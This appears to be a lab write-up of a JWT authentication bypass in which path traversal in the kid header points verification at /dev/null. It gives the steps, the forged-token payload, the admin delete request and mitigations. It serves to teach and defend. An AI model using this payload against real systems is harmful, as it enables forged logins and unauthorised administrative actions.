# JWT Authentication Bypass via kid Header Path Traversal

## Vulnerability Name

JWT verification key selection through path traversal in the `kid` header.

## Description

The server used the JWT `kid` header to locate the verification key without safely constraining the path. By setting `kid` to a traversal path ending at `/dev/null`, the server used predictable empty file contents as the HMAC key.

## Exploitation Steps

1. Logged in as `wiener:peter` and captured the JWT session cookie from Burp Proxy HTTP history.
2. Changed the JWT payload `sub` claim to `administrator`.
3. Set the JWT header `kid` to `../../../../../../../dev/null`.
4. Signed the token with HS256 using an empty secret.
5. Replayed the admin delete request and confirmed the lab banner changed to `Solved`.

## Payloads Used

```json
{"kid":"../../../../../../../dev/null","alg":"HS256"}
```

```text
HMAC-SHA256 secret: empty string
GET /admin/delete?username=carlos
```

## Mitigation Techniques

- Do not derive verification-key paths directly from JWT headers.
- Resolve key IDs through a server-side allowlist or key registry.
- Reject path separators and traversal sequences in key identifiers.
- Keep JWT algorithm and key selection policy fixed server-side.

## Key Learnings

The `kid` value is untrusted input. Treating it as a filesystem path lets attackers choose predictable key material and forge valid tokens.
